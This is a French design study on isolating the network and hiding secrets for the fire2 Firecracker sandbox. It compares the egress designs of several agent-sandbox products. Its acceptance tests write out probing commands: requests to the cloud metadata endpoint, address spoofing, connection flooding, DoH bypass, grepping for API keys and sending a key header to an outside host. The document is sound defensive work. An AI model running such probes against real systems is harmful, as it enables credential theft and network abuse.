Autre approche : **pas d'interface réseau du tout** dans le processus (`bubblewrap` retire le netns), tout passe par un proxy HTTP et un proxy SOCKS5 de l'hôte, joints par un socket Unix monté dans la sandbox ([README:122-126](https://github.com/anthropic-experimental/sandbox-runtime/blob/47408b1994099a3c42dbb849e95d225dbfabaf2b/README.md?plain=1#L122-L126)). Liste de domaines, refus par défaut (« An empty allowedDomains list means no network access »). Vérification de l'adresse résolue avant la connexion, pour que le nom autorisé ne pointe pas sur l'hôte ([README:466](https://github.com/anthropic-experimental/sandbox-runtime/blob/47408b1994099a3c42dbb849e95d225dbfabaf2b/README.md?plain=1#L466), [resolved-address-guard.ts:1-30](https://github.com/anthropic-experimental/sandbox-runtime/blob/47408b1994099a3c42dbb849e95d225dbfabaf2b/src/sandbox/resolved-address-guard.ts#L1-L30)). Liste de métadonnées cloud, y compris celles hors `169.254/16` (Alibaba `100.100.100.200`, Azure `168.63.129.16`, Oracle Classic `192.0.0.192`, même fichier, lignes 47-55).

**Secrets masqués** : une variable ou un fichier devient `fake_value_<uuid4>` dans la sandbox, le proxy le remplace par la vraie valeur vers les `injectHosts` seulement, et **chaque jeton factice n'est échangé que pour son propre hôte** (pas de blanchiment du jeton A via l'hôte de B) ; le masquage exige la terminaison TLS ([credential-sentinel.ts:1-60](https://github.com/anthropic-experimental/sandbox-runtime/blob/47408b1994099a3c42dbb849e95d225dbfabaf2b/src/sandbox/credential-sentinel.ts#L1-L60), [README:631](https://github.com/anthropic-experimental/sandbox-runtime/blob/47408b1994099a3c42dbb849e95d225dbfabaf2b/README.md?plain=1#L631)). Limites écrites par les auteurs : le filtre ne regarde que le domaine, et le domain fronting peut contourner ([README:1365-1370](https://github.com/anthropic-experimental/sandbox-runtime/blob/47408b1994099a3c42dbb849e95d225dbfabaf2b/README.md?plain=1#L1365-L1370)).

Pour fire2 : le modèle « pas de réseau + proxy hôte » correspond presque exactement à ce que fire2 a déjà (netns avec `lo`). Une variante serait de donner à la VM un **seul** chemin : un proxy explicite sur l'hôte via vsock, sans carte réseau du tout (voir §4, niveau N1bis).

### 3.5 Codex (commit [4681928](https://github.com/openai/codex/tree/46819280253eb9f1eb4a2d4ea19b50cccaa055a9))

`codex-network-proxy` : proxy HTTP (`127.0.0.1:3128`) et SOCKS5 (`:8081`) local ; liste de domaines (le joker global `*` est refusé) ; **les noms qui résolvent vers du privé sont bloqués même autorisés** ; l'écoute hors loopback est réduite à loopback sauf option nommée `dangerously_allow_non_loopback_proxy` ; MITM HTTPS activé par un mode « limited » ou des hooks, avec une CA gardée en mémoire et des variables d'environnement qui pointent les clients vers le certificat public ; des hooks par hôte, méthode, préfixe de chemin, avec des actions comme retirer l'en-tête `authorization` ([README:1-70](https://github.com/openai/codex/blob/46819280253eb9f1eb4a2d4ea19b50cccaa055a9/codex-rs/network-proxy/README.md?plain=1#L1-L70)). Le dossier contient aussi un courtier de secrets, des jetons JWT et SigV4 (`credential_broker`, `aws_sigv4.rs`, `jwt_grant.rs`) que je n'ai pas lus en entier **[incertain]**.

Idée à garder : **rejeter l'option dangereuse par son nom**. Une option qui désactive une protection doit s'appeler comme telle.

### 3.6 Cloudflare Sandbox et Vercel Sandbox (docs)

- **Cloudflare** : internet coupé par défaut si `enableInternet = false` ; seuls 80, 443 et DNS fonctionnent, le HTTPS n'est intercepté que si `interceptHttps = true`, avec une CA éphémère écrite dans `/etc/cloudflare/certs/` ; les gestionnaires sortants tournent hors de la sandbox et « can hold secrets that the sandbox itself never sees » ; ordre : `deniedHosts`, `allowedHosts`, gestionnaires par hôte, puis catch-all ([guide, lu le 23/12/2026](https://developers.cloudflare.com/sandbox/guides/outbound-traffic/)). Note : la page décrit le SDK 0.x.
- **Vercel** : trois politiques (`allow-all` par défaut, `deny-all`, liste utilisateur), politique modifiable sans redémarrage ; `transform` d'en-têtes avec TLS terminé et une CA par sandbox ; les en-têtes injectés remplacent ceux du code de la sandbox ; Postgres : domaine filtré, pas de transformation ; IP littérale ou DNS personnalisé dans une plage autorisée contourne SNI et secrets ; **pour un domaine ordinaire autorisé, TLS n'est pas terminé** (SNI seulement), d'où la mise en garde sur le fronting ([firewall](https://vercel.com/docs/sandbox/concepts/firewall.md), page mise à jour le 02/12/2026, lue le 23/12/2026). Leur remède contre le fronting : forcer `Host` par règle `transform`.

### 3.7 Fly `tokenizer` (commit [6cafe1d](https://github.com/superfly/tokenizer/tree/6cafe1d230d99b538832914357e9baba5a7cc323))

Le plus simple des modèles. Un **proxy HTTP explicite** : le client chiffre son secret avec la clé publique du proxy (NaCl sealed box), l'envoie dans l'en-tête `Proxy-Tokenizer`, et le proxy le déchiffre et l'injecte (`Authorization: Bearer …`, un autre en-tête, un paramètre de requête, une signature HMAC, SigV4, JWT) ([README:1-60](https://github.com/superfly/tokenizer/blob/6cafe1d230d99b538832914357e9baba5a7cc323/README.md?plain=1#L1-L60)). Le secret scellé porte ses propres conditions : jeton d'authentification du client (`bearer_auth.digest`) et liste d'hôtes de destination (`allowed_hosts`, [secret.go:68](https://github.com/superfly/tokenizer/blob/6cafe1d230d99b538832914357e9baba5a7cc323/secret.go#L68)). Le client parle en **HTTP clair au proxy**, qui passe en HTTPS vers le service : pas de MITM ni de CA à installer, au prix d'un client qui doit connaître le proxy et envoyer `http://` (« assumes … a secure transport (a VPN) »).

Intérêt pour fire2 : **le proxy ne voit jamais le secret en clair avant d'avoir vérifié l'hôte, et le secret scellé peut vivre n'importe où** (dans la VM, dans un snapshot, dans la base) sans être exploitable ailleurs que par ce proxy. C'est la propriété qui compte pour les snapshots (§5).

## 4. Mécanismes, compromis

| Mécanisme | Ce qu'il arrête | Ce qu'il laisse passer | Coût de mise en œuvre pour fire2 |
|---|---|---|---|
| nftables par IP/CIDR, refus des plages privées | Hôte, tailnet, métadonnées, LAN | Tout le reste d'internet | Faible : un jeu de règles dans le netns par VM |
| `ipset` / ensemble nft alimenté par le DNS (OpenSandbox) | Tout sauf les IP résolues de noms autorisés | Autre nom sur la même IP de CDN ; tunnel DNS vers le proxy DNS lui-même | Moyen : proxy DNS en Go (`miekg/dns`), baux, redirection du port 53 |
| Proxy transparent avec lecture du SNI/Host (E2B) | Domaines non autorisés en HTTP(S) ; fronting (si l'hôte rouvre lui-même) | QUIC/UDP, ECH, tout port non-80/443 (CIDR seulement), IP littérale | Moyen : `REDIRECT` dans le netns, `SO_ORIGINAL_DST`, bibliothèque `tcpproxy` |
| Proxy MITM avec CA par sandbox | Tout ce qui est lisible en HTTP : chemin, méthode, en-têtes, secrets | Épinglage de certificats, clients qui ignorent la CA, protocoles non HTTP | Élevé : CA, installation dans la VM (Go, Node, Python, Java, curl n'ont pas la même variable), HTTP/2, WebSocket |
| Proxy explicite `HTTP_PROXY` | Rien si le code l'ignore ; avec « pas de route sauf vers le proxy », tout | Les programmes qui ne lisent pas la variable échouent au lieu de contourner (si le réseau est coupé) | Faible : mais les outils qui ne gèrent pas les proxys cassent |
| Jetons à portée réduite (GitHub fine-grained, jetons courts) | L'impact d'une fuite | Rien : ce n'est pas un contrôle réseau | Faible, hors fire2 : à documenter pour l'utilisateur |
| Pas de carte réseau + proxy via vsock | Tout contournement L3 : la VM n'a qu'un chemin | Les outils qui n'utilisent pas le proxy | Moyen : un petit relais dans l'agent et sur l'hôte ; la VM n'a aucune IP |

À propos du SNI : **ECH** (RFC 9849) et **QUIC** sont les deux raisons pour lesquelles un filtre par SNI ne tient pas seul. Réponses pratiques : refuser l'UDP hors DNS (donc pas de QUIC, les clients retombent sur TCP) et, si un client envoie ECH vers un domaine autorisé, bloquer ou accepter selon l'objectif ; pour un outil d'agents de dev ce cas est rare **[incertain]**.

## 5. Progression pour fire2 : quatre niveaux

Principes : chaque niveau est livrable et utile **sans les suivants** ; chaque niveau a une preuve qui réussit et une qui échoue ; le refus par défaut vient avant l'ouverture. Les commandes utilisent l'API HTTP de fire2 (`POST /api/sandboxes`, `POST /api/sandboxes/{id}/exec` avec `{"command":[...]}`, [http.go:54-58](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/packages/orchestrator/http.go#L54-L58), [:72-76](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/packages/orchestrator/http.go#L72-L76)) ; `X` désigne une sandbox créée, `$T` un jeton de session. Ce sont des **critères de recette à écrire**, pas des résultats mesurés : aucune VM n'a pu tourner pendant cette recherche (pas de `/dev/kvm`).

### N0. Fermer le plan de contrôle (avant tout réseau dans la VM)

À faire même si le réseau n'arrive jamais : c'est un défaut présent aujourd'hui.

Étapes :
1. **Authentifier le gRPC** dans les deux sens. Deux voies, de la plus simple à la plus complète : (a) un secret partagé par worker dans un intercepteur gRPC unaire et en flux (métadonnée `authorization`), comparé en temps constant, remis par Ansible ; (b) mTLS avec une CA à soi (E2B le fait, optionnel, par un paquet à part : [mtls/doc.go](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/shared/pkg/mtls/doc.go)). Commencer par (a).
2. **Enregistrement des workers** : un jeton d'enrôlement distinct, et refus d'une adresse annoncée hors du tailnet (la plage `100.64.0.0/10`).
3. **Refuser de démarrer sans adresse privée** : aujourd'hui l'échec de `tailscale ip -4` se termine par une écoute sur toutes les interfaces ([config.go:14-20](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/app/config.go#L14-L20)). Remplacer par une sortie en erreur, sauf variable explicite « développement ».
4. **Politique Tailscale (ACL)** : seuls les nœuds orchestrateur parlent aux workers et inversement ; les workers entre eux, non.
5. **Inscription** : fermer `signup` par défaut (variable d'activation ou code d'invitation), quota de sandboxes par utilisateur, limite de débit sur `/api/auth/*`, et retirer `RealIP` ou le restreindre à un proxy de confiance.
6. Pare-feu de l'hôte worker (nftables, table `inet fire2_host`) : la chaîne `input` n'accepte le port du worker que depuis l'IP de l'orchestrateur sur `tailscale0`. Fixer `WORKER_PORT` (le `0` éphémère rend la règle impossible à écrire).

Preuves :
- Doit **réussir** : `grpcurl -H "authorization: Bearer $WORKER_TOKEN" -plaintext <worker>:<port> worker.v1.WorkerService/GetWorkerInfo` renvoie les infos.
- Doit **échouer** : le même appel sans l'en-tête, ou avec un jeton faux, renvoie `Unauthenticated` (code 16) ; `ExecInSandbox` idem.
- Doit **échouer** : démarrer `worker` sur une machine sans Tailscale se termine avec un code non nul et un message qui nomme la variable de contournement.
- Doit **échouer** : depuis un nœud du tailnet qui n'est pas l'orchestrateur, `nc -vz <worker> <port>` expire (ACL ou règle nft).
- Doit **échouer** : `curl -X POST …/api/auth/signup` répond 403 quand l'inscription est fermée.
- Test automatisé : un test Go qui lance `ServeGRPC` avec l'intercepteur et vérifie les trois cas ci-dessus. Le dépôt a déjà un faux worker de test (`internal/testutil/fakeworker.go`).

### N1. Réseau à refus par défaut vers l'hôte et le privé

Donne un accès internet à la VM sans qu'elle puisse toucher l'hôte, le tailnet ni les métadonnées. Utile seul : « le réseau, sans la maison ».

Notions : `veth`/`tap`, routage et NAT dans un netns, `nftables` (famille `inet`, chaînes `input` et `forward`), `conntrack`, `rp_filter`, `SO_MARK`. Lire : [network-setup.md](https://github.com/firecracker-microvm/firecracker/blob/4c4355622379786165d92128ee3c452cc8362fd1/docs/network-setup.md), la section « Filtering Guest Egress » de Firecracker, et la chaîne `PREROUTE_FILTER` d'E2B comme exemple d'ordre des règles ([firewall.go:750-795](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/sandbox/network/firewall.go#L750-L795)).

Étapes :
1. Dans le netns de la VM : un `tap` pour Firecracker, une paire `veth` vers l'hôte, adresses `/30` par VM prises dans une plage dédiée (par exemple `10.200.0.0/16`), IP et MAC fixées par l'hôte (pas de DHCP dans la VM).
2. Désactiver l'IPv6 dans le netns (`net.ipv6.conf.all.disable_ipv6=1`) ; sinon les règles IPv4 sont contournées.
3. **Sur l'hôte**, règles dans une table dédiée :
   - `input` : tout paquet venant de `veth-*` vers une adresse locale de l'hôte est refusé (y compris l'IP Tailscale), sauf éventuellement le DNS de l'hôte si on y choisit un résolveur ;
   - `forward` : refuser les destinations `10/8`, `100.64/10`, `127/8`, `169.254/16`, `172.16/12`, `192.168/16`, plus les adresses de métadonnées des fournisseurs connus (liste de [sandbox-runtime](https://github.com/anthropic-experimental/sandbox-runtime/blob/47408b1994099a3c42dbb849e95d225dbfabaf2b/src/sandbox/resolved-address-guard.ts#L47-L55)) ; refuser tout ce qui vient d'une adresse source autre que celle de la VM (anti-usurpation) ;
   - refuser l'UDP sauf DNS (53) vers le résolveur choisi ; refuser TCP 25, 465, 587 (spam) ;
   - NAT sortant (`masquerade`) seulement pour la plage des VM.
4. Limites : `ct count over N` (connexions simultanées) et un débit par VM (`tc` ou `limit rate` nft), et le limiteur de débit du réseau de Firecracker sur l'interface ([prod-host-setup.md:282-300](https://github.com/firecracker-microvm/firecracker/blob/4c4355622379786165d92128ee3c452cc8362fd1/docs/prod-host-setup.md#L282-L300)).
5. Journaliser les nouvelles connexions sortantes (nft `log` ou `conntrack -E`) avec l'identifiant de VM : le contact d'abus doit pouvoir répondre.
6. Mode par sandbox à la création : `network: "off" | "internet"`, défaut **`off`**. Ne pas copier le défaut d'E2B.
7. Cohabiter avec le jailer : le shim lance déjà le jailer dans `CLONE_NEWNET` ([ARCHITECTURE.md:39](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/docs/ARCHITECTURE.md?plain=1#L39)) ; les `tap` doivent être créés dans ce netns, avec le bon propriétaire. Piège à étudier : le jailer ne nettoie pas, et fire2 reconstruit tout à chaque `Spawn` ; la création du réseau doit être de même idempotente.

Preuves (dans la VM, via `exec`) :
- Doit **réussir** : `curl -sS --max-time 10 -o /dev/null -w '%{http_code}\n' https://example.com` donne `200` (ou `301`).
- Doit **échouer** : `curl -sS --max-time 5 http://169.254.169.254/` → délai dépassé, pas de réponse.
- Doit **échouer** : `curl -sS --max-time 5 http://<IP Tailscale du worker>:<port du gRPC>/` → délai dépassé, et le worker ne voit aucune connexion (journal) ; idem vers l'IP de l'orchestrateur et vers `127.0.0.1` **de l'hôte** (impossible à joindre : adresse de la passerelle seulement).
- Doit **échouer** : `curl -6 --max-time 5 https://ipv6.google.com` → réseau injoignable.
- Doit **échouer** : `nc -vz -w 5 smtp.gmail.com 25` → délai dépassé.
- Doit **échouer** : `dig @1.1.1.1 example.com +time=3 +tries=1` si l'on impose son résolveur ; `dig @<résolveur imposé> example.com` réussit.
- Doit **échouer** : forger une adresse source (`ip addr add 10.200.9.9/32 dev eth0`, puis `curl --interface 10.200.9.9 …`) → rien ne sort.
- Doit **échouer** : ouvrir 5 000 connexions (`for i in $(seq 5000); do nc -w 30 example.com 80 & done`) → la limite par VM les coupe, l'hôte garde un `conntrack` sain.
- Sur l'hôte : `nft list ruleset | grep -c fire2` non nul ; après suppression de la VM, le compte revient à zéro (pas de règle orpheline, comme le test « B1, rien ne reste » de fire2).

Variante **N1bis** (à comparer, plus petite à écrire, moins compatible) : pas de `tap` du tout ; la VM reçoit un relais HTTP CONNECT par vsock (même mécanisme que l'agent), et `HTTP_PROXY` pointe dessus. Aucun contournement L3 n'est possible, et c'est la forme de sandbox-runtime. Défaut : les outils qui n'obéissent pas à `HTTP_PROXY` (SSH, Git sur ssh, `apt` configuré à la main) cassent. Choisir selon les agents visés : Claude Code et Codex lisent les variables de proxy.

### N2. Liste de domaines autorisés

Utile seul : « cette sandbox n'a le droit de parler qu'à `github.com`, `pypi.org`, `registry.npmjs.org` et `api.anthropic.com` ».

Deux voies, à choisir après avoir lu les deux codes :

| | Voie A, DNS + ensemble nft (OpenSandbox) | Voie B, proxy transparent SNI/Host (E2B) |
|---|---|---|
| Idée | Le proxy DNS ne répond que pour les noms permis, ajoute les IP avec un bail | `REDIRECT` des ports 80/443 vers un proxy qui lit le nom |
| Plus | Pas de proxy sur le chemin des données, tous ports et protocoles | Décision par nom au moment de la connexion ; peut rouvrir lui-même vers le nom et vérifier l'IP (anti-rebinding) |
| Moins | Autorisation par IP (CDN partagés), le DNS est un point critique | QUIC/UDP et autres ports non filtrés par nom ; code de proxy à maintenir |
| Pour fire2 | Plus simple si l'on veut tenir le projet seul | Plus fidèle à E2B |

**Recommandation [déduction]** : la voie A pour commencer (moins de code qui voit les données), en gardant le tcpfirewall d'E2B comme référence pour la voie B si l'on veut un jour la décision par nom.

Étapes (voie A) :
1. Résolveur DNS en Go dans l'hôte (bibliothèque `miekg/dns`, comme OpenSandbox), à l'écoute dans le netns ; le port 53 sortant de la VM est redirigé vers lui.
2. Pour un nom autorisé : résoudre en amont, **rejeter** une réponse qui contient une IP privée (anti-rebinding), ajouter les IP à l'ensemble nft de la VM avec un bail, puis répondre.
3. Pour un nom refusé : `NXDOMAIN`. Limiter la longueur et le nombre de requêtes DNS par minute (parade partielle contre le tunnel DNS).
4. Bloquer 853 et les points DoH connus (liste à tenir à jour ; c'est de l'effort récurrent **[incertain]** à chiffrer).
5. Mode d'API : `network: {allow: ["pypi.org", "*.github.com"]}`, avec les règles de N1 qui passent **avant** (plancher de refus qui ne se lève pas, comme le « platform deny floor » d'OpenSandbox).
6. Écrire dans la doc les limites : tunnel DNS résiduel, IP partagée avec d'autres noms, ECH.

Preuves :
- Doit **réussir** : avec `allow: ["pypi.org","files.pythonhosted.org"]`, `pip download requests --no-deps -d /tmp/x` réussit.
- Doit **échouer** : dans la même VM, `curl -sS --max-time 5 https://example.com` échoue (nom non résolu, `NXDOMAIN`).
- Doit **échouer** : `curl -sS --max-time 5 --resolve example.com:443:93.184.216.34 https://example.com` échoue (IP non dans l'ensemble, même en forçant le nom).
- Doit **échouer** : `curl -sS --max-time 5 https://1.1.1.1` échoue (IP littérale sans bail).
- Doit **échouer** : `curl -sS --max-time 5 --doh-url https://1.1.1.1/dns-query https://example.com` échoue.
- Doit **échouer** : un domaine autorisé dont l'enregistrement pointe sur `127.0.0.1` ou `100.64.x.x` (le test lance un petit serveur DNS de test, pas internet) → le proxy DNS répond `SERVFAIL` ou `REFUSED`.
- Doit **échouer** : le bail expire : une IP autorisée, sans connexion ouverte, n'est plus joignable après le délai (test avec un bail de 5 s).
- Doit **réussir** : une connexion ouverte avant l'expiration du bail continue de passer.

### N3. Secrets hors de la VM

Utile seul : l'agent peut appeler `api.anthropic.com` ou pousser sur GitHub **sans que la clé soit dans la VM**. Une injection de prompt ou un `printenv` ne révèle rien d'utile.

Trois formes, de la moins chère à la plus complète :

| Forme | Principe | À savoir |
|---|---|---|
| **N3a. Proxy explicite à jeton factice** (type Fly tokenizer) | La VM reçoit `ANTHROPIC_API_KEY=fake_…` et `ANTHROPIC_BASE_URL=http://<hôte>:<port>` ; le proxy remplace l'en-tête | Sans MITM ni CA : le client parle HTTP clair à l'hôte, sur un lien qui ne sort pas de la machine. Marche pour les API dont on peut changer l'URL de base |
| **N3b. Sentinelle + proxy TLS transparent** (microsandbox, sandbox-runtime, OpenSandbox) | CA par sandbox dans la VM ; le proxy déchiffre, substitue le jeton factice par le vrai **seulement vers les hôtes prévus** | Marche avec les outils sans changer leur configuration, mais il faut installer la CA partout |
| **N3c. Règle `transform` par domaine** (SDK E2B, Vercel) | L'utilisateur donne `domaine → en-têtes` ; le proxy les pose et remplace ceux de la VM | L'interface la plus simple pour l'utilisateur ; même mécanique que N3b |

**Recommandation [déduction]** : N3a d'abord. C'est 200 lignes de Go, ça tient avec ce que N2 a déjà mis en place (le proxy est un service de l'hôte joint par un chemin autorisé), et ça évite d'écrire un MITM, qui est le plus gros risque de code du sujet. N3b vient seulement si des agents l'exigent (Git sur HTTPS avec un jeton, par exemple).

Règles de conception reprises du code lu :
- **Un secret par hôte de destination** ; l'échange refusé si l'hôte ne correspond pas (sandbox-runtime, tokenizer).
- **Écraser l'en-tête de la VM**, ne pas ajouter (Vercel). Sinon l'agent envoie son propre `Authorization`.
- **Liste blanche des en-têtes** où le jeton peut apparaître (microsandbox : un serveur qui renvoie l'en-tête en écho fait fuir le secret).
- **Jamais de secret dans le disque de la VM, ni dans un snapshot** : voir plus bas. Le secret vit dans la mémoire du proxy ou chiffré dans la base de l'orchestrateur.
- **Portée réduite chez le fournisseur** : un jeton GitHub fine-grained limité au dépôt, une clé API plafonnée en dépense. Aucun proxy ne protège contre un jeton trop puissant.
- Journaliser chaque substitution (hôte, méthode, chemin ; jamais la valeur).
- Comportement en cas de fuite détectée (le jeton factice est envoyé vers un autre hôte) : bloquer et journaliser par défaut, option « détruire la sandbox » (microsandbox).

Preuves :
- Doit **réussir** : dans la VM, `printenv ANTHROPIC_API_KEY` affiche `fake_value_…` ; `curl -sS -H "x-api-key: $ANTHROPIC_API_KEY" http://<hôte>:<port>/v1/models` renvoie `200` (le proxy a posé la vraie clé).
- Doit **échouer** : `grep -r "sk-ant" / 2>/dev/null` dans la VM ne trouve rien (aucun fichier, aucune variable, aucun `/proc/*/environ` ne contient la vraie clé).
- Doit **échouer** : la même requête vers un autre hôte (`curl -H "x-api-key: $ANTHROPIC_API_KEY" https://example.com/`) part avec le jeton factice ou est bloquée, mais **jamais** avec la vraie clé ; un serveur d'écho de test, lancé sur l'hôte avec un domaine de test autorisé, ne reçoit jamais la valeur réelle.
- Doit **échouer** : un en-tête `Authorization: Bearer <jeton d'un autre hôte>` n'est pas échangé vers cet hôte-ci.
- Doit **échouer** : le jeton est dans le corps (`-d "$ANTHROPIC_API_KEY"`) quand seul l'en-tête est permis → bloqué.
- Doit **réussir** : détruire la VM et lire le disque de son volume (`dd` du volume dm-thin puis `strings | grep sk-ant`) → rien.
- Test automatisé : un serveur HTTP d'écho de test dans le test Go, et la vérification qu'il ne reçoit jamais la vraie valeur.

### N4 (optionnel). Voir et couper

Compteurs par VM (octets, connexions, refus), alerte sur le scan (beaucoup de destinations distinctes sur peu de temps ; OpenSandbox a un détecteur nommé « scan detection », [egress.md:68](https://github.com/alibaba/OpenSandbox/blob/b437b31254c47abe98c890fd176c04481eacbb5a/docs/architecture/network/egress.md?plain=1#L68)), et une commande d'urgence qui détruit les VM d'un compte. Peu coûteux à partir de N1.

## 6. L'ordre « réseau puis snapshots » : ce que disent les preuves

Je ne conteste pas l'ordre, je le précise.

1. **N0 et N1 avant d'ouvrir internet.** Sans eux, ajouter un `tap` donne à la VM un chemin vers le gRPC non authentifié d'un processus root. C'est un bug de sécurité qu'un réseau « simple » introduirait.
2. **Le réseau est un prérequis pratique des snapshots, pas l'inverse** : un snapshot Firecracker contient l'état de la carte réseau, et la restauration demande de recréer le même `tap` ; la doc dédie une page aux clones ([network-for-clones.md](https://github.com/firecracker-microvm/firecracker/blob/4c4355622379786165d92128ee3c452cc8362fd1/docs/snapshotting/network-for-clones.md), non relue en entier **[incertain]**). Les adresses fixes par VM de N1 (netns, `/30` stable) simplifient cette restauration. Voir le document des snapshots pour la suite.
3. **N3 avant les snapshots, ou au moins avant les images partagées.** Une VM dont l'environnement contient la vraie clé, puis snapshotée, copie la clé dans le fichier mémoire et le disque. Si le snapshot est cloné ou partagé, la clé l'est aussi. Avec des jetons factices, un snapshot est sûr à dupliquer. C'est un argument de sécurité en faveur d'un N3 simple avant le premier snapshot partageable. Si ce n'est pas possible, règle provisoire : un snapshot ne se prend jamais sur une VM qui a reçu un secret.
4. Le réseau n'est **pas** nécessaire à un premier snapshot (une VM sans réseau, comme aujourd'hui, se snapshote). L'auteur peut donc écrire ses snapshots en parallèle de N1 sans bloquer : les deux touchent des zones différentes, à une réserve près : la limite `RLIMIT_FSIZE` de 64 Mio que l'ARCHITECTURE signale déjà pour les snapshots ([ARCHITECTURE.md, « Impact on future snapshots »](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/docs/ARCHITECTURE.md?plain=1#L47)).

## 7. À copier, à simplifier, à ne pas copier

**À copier d'E2B**
- Les règles dans le **netns de la VM**, et l'ordre : établi, autorisations de l'opérateur, refus de l'opérateur, listes utilisateur, défaut.
- La liste de plages toujours refusées, avec `100.64/10` qui couvre Tailscale.
- Rouvrir la connexion vers le **nom** et vérifier l'IP résolue (anti-spoof et anti-rebinding).
- Un plancher de refus que l'utilisateur ne peut pas lever (idée d'OpenSandbox, même effet).

**À simplifier**
- Une seule politique par sandbox à la création (`off`, `internet`, `allow:[domaines]`), sans modification à chaud pour commencer.
- Un seul mécanisme de filtrage par domaine, pas deux couches.
- Secrets : un proxy explicite à jeton factice avant tout MITM.

**À ne pas copier d'E2B**
- **Autoriser tout par défaut.** Pour un projet gratuit hébergé sur une IP personnelle, le défaut doit être « pas de réseau ».
- **Des règles IPv4 seulement** avec un IPv6 laissé au hasard : désactiver l'IPv6 dans le netns.
- **DNS ouvert vers 8.8.8.8** avec une liste de domaines : un proxy DNS à soi ferme un contournement de plus.
- **La configuration par feature flags** (limites de connexions, modes UDP) : fire2 est un petit projet, des variables d'environnement ou la configuration du worker suffisent.
- **Un produit fermé derrière une interface** (`EgressProxy`, `CABundle`) : le contrat « domaine → en-têtes » se copie, pas l'architecture à deux éditions.
- **Les secrets en clair dans la requête de création** : E2B met les en-têtes dans la configuration envoyée à l'orchestrateur ([orchestrator.proto:130-155](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/orchestrator.proto#L130-L155)) ; ce n'est sûr qu'avec un gRPC authentifié et chiffré, donc **après N0**.

## Incertitudes

- Je n'ai exécuté **aucune** des preuves proposées : pas de `/dev/kvm`, aucune VM. Elles sont des critères de recette. Le point le plus important à tester en premier est le chemin VM vers l'IP Tailscale de l'hôte (§2.2), que je déduis du fonctionnement du noyau sans l'avoir observé.
- Le code de transformation d'en-têtes d'E2B n'est pas dans `e2b-infra` tel que cloné ; ce qu'il fait réellement en production est inconnu. Je n'ai que le SDK, le protocole et l'interface.
- Dans E2B, la gestion de l'IPv6 côté VM (route, adresse) n'a pas été vérifiée.
- microsandbox : j'ai lu l'architecture et le gestionnaire de secrets en partie (en-têtes de fichier, structures, signatures), pas les 8 500 lignes de `handler.rs` ; le code HTTP/2 (HPACK) n'est pas relu.
- Codex : `credential_broker`, `jwt_grant`, `aws_sigv4` non lus.
- Conditions d'abus de Contabo et d'Oracle non lues. Chiffres de part de trafic ECH et QUIC non mesurés.
- La liste des points DoH à bloquer vieillit ; le coût d'entretien n'est pas chiffré.
- Cloudflare : page de la version 0.x du SDK ; la version 1.0 peut différer.
- L'idée « faux worker via `RegisterWorker` » est une déduction de lecture ; non testée.

## Sources

Commits épinglés (lus localement, `/home/camil/dev/_fire2-sources/`).

- fire2 : [3ab2f45](https://github.com/Nallanos/fire2/tree/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7) ; fichiers cités : `internal/app/app.go`, `internal/app/config.go`, `cmd/worker/main.go`, `cmd/api/main.go`, `cmd/agent/main.go`, `internal/packages/worker/grpc_client.go`, `internal/packages/orchestrator/{event_grpc,worker_pool,http,auth_http}.go`, `internal/packages/auth/service.go`, `proto/{worker,orchestrator,agent}/v1/*.proto`, `docs/ARCHITECTURE.md`.
- E2B infra : [1753014](https://github.com/e2b-dev/infra/tree/17530141eaf09b873dd3fe0707398891fb44c063) ; E2B SDK : [3740c66](https://github.com/e2b-dev/E2B/tree/3740c6686fa2710fba329972d697659077358537).
- microsandbox : [59c360a](https://github.com/superradcompany/microsandbox/tree/59c360a48837fa7614e934633006a8298a5c5a33).
- OpenSandbox : [b437b31](https://github.com/alibaba/OpenSandbox/tree/b437b31254c47abe98c890fd176c04481eacbb5a).
- sandbox-runtime : [47408b1](https://github.com/anthropic-experimental/sandbox-runtime/tree/47408b1994099a3c42dbb849e95d225dbfabaf2b), cloné en `/tmp/srt` (hors de `_fire2-sources`).
- Fly tokenizer : [6cafe1d](https://github.com/superfly/tokenizer/tree/6cafe1d230d99b538832914357e9baba5a7cc323) ; cloné dans `_fire2-sources/tokenizer`.
- Codex : [4681928](https://github.com/openai/codex/tree/46819280253eb9f1eb4a2d4ea19b50cccaa055a9).
- Firecracker : [4c43556](https://github.com/firecracker-microvm/firecracker/tree/4c4355622379786165d92128ee3c452cc8362fd1).
- Pages web lues le 23/12/2026 : [Vercel Sandbox Firewall](https://vercel.com/docs/sandbox/concepts/firewall.md) ; [Cloudflare Sandbox, outbound traffic](https://developers.cloudflare.com/sandbox/guides/outbound-traffic/) ; [Simon Willison, The lethal trifecta (16/06/2025)](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/) ; [IETF, ECH deployment considerations, brouillon 09](https://datatracker.ietf.org/doc/html/draft-campling-ech-deployment-considerations-09) (RFC 9849 cité par des résultats de recherche, texte du RFC non relu) ; [GitHub, Actions et mainteneurs, 22/04/2021](https://github.blog/open-source/maintainers/github-actions-update-helping-maintainers-combat-bad-actors/) ; [Trend Micro, 2022](https://www.trendmicro.com/en_hk/research/22/g/unpacking-cloud-based-cryptocurrency-miners-that-abuse-github-ac.html).
